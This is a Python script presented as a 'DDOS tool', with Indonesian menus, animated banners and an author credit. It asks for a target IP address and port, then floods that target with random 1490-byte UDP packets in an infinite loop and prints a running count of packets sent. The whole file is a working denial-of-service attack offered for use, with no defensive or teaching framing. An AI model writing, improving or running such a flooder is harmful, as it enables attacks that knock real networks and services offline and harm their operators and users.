import sys, os, time, socket, random
from datetime import datetime

now = datetime.now()
hour = now.hour
minute = now.minute
day = now.day
month = now.month
year = now.year

def tampil(x):
    w = {'m': 31, 'h': 32, 'k': 33, 'b': 34, 'p': 35, 'c': 36}
    for i in w:
        x = x.replace('\r%s' % i, '\x1b[%s;1m' % w[i])
    x += '\x1b[0m'
    x = x.replace('\r0', '\x1b[0m')
    print(x)

def mengetik(s):
    for c in s + '\n':
        sys.stdout.write(c)
        sys.stdout.flush()
        time.sleep(random.random() * 0.1)

# إنشاء اتصال من نوع UDP
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes_data = random._urandom(1490)
os.system('clear')

mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[32;1mSelamat datang di tool DDOS')
print()
time.sleep(1)

mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[36;1mJadwal DDOS attack Team')
print()
time.sleep(2)

mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[95mTarget Ready...')
time.sleep(1)
print()

toolbar_width = 50
sys.stdout.write('[%s]' % ('-' * toolbar_width))
sys.stdout.flush()

for i in range(toolbar_width):
    sys.stdout.write('\r')
    sys.stdout.flush()
    sys.stdout.write('[')
    sys.stdout.write('#' * (i + 1))
    sys.stdout.flush()
    time.sleep(0.1)

time.sleep(2)
os.system('clear')

print('\x1b[94m_     _ \x1b[91m       \x1b[95m.-.     oo\x1b[92m_    ')
print('\x1b[94m  /||_  \x1b[91m/||_   \x1b[95m c(O_O)c  \x1b[92m/  _)-< ')
print("\x1b[94m/o_)  /o\x1b[91m_)  ,'.\x1b[95m---.`, \\__\x1b[92m `.  ")
print('\x1b[94m  / |(\\ \x1b[91m/ |(\\ /\x1b[95m /|_|_|\\ /\x1b[92m   `. | ')
print('\x1b[94m  | | ))\x1b[91m| | ))|\x1b[95m \\_____/ |\x1b[92m   _| | ')
print("\x1b[94m  | |// \x1b[91m| |// '\x1b[95m. `---' .`\x1b[92m,-'   | ")
print("\x1b[94m  \\__/  \x1b[91m\\__/   \x1b[95m `-...-' (\x1b[92m_..--'  ")
print()
print('\x1b[94m===================== \x1b[91m=====================')
print()
print('\x1b[92mAuthor   : \x1b[36;1mms_loran')
print('\x1b[92mgithub   : \x1b[36;1mhttps://github.com/clowncell10219-crypto')
print()
print('\x1b[92m===================== \x1b[95m=====================')
print()

ip = input('\x1b[34;1m<|\x1b[91m-----#~\x1b[32;1m$ \x1b[36;1mIP Target : ')
port = int(input('\x1b[34;1m<|\x1b[91m-----#~\x1b[32;1m$ \x1b[36;1mPort      : '))

os.system('clear')

for num in range(1, 101):
    time.sleep(0.05)
    print('\x1b[94mPersiapan \x1b[91m%d%% \x1b[92mMenyerang...' % num)

time.sleep(1)
os.system('clear')
print('\x1b[31;1mAttacking target IP: %s on Port: %d ......\x1b[0m' % (ip, port))
time.sleep(2)

sent = 0
while True:
    sock.sendto(bytes_data, (ip, port))
    sent = sent + 1
    print('\x1b[32;1mMengirim \x1b[31;1m%d \x1b[34;1mpaket ke \x1b[36;1m%s\x1b[0m' % (sent, ip))
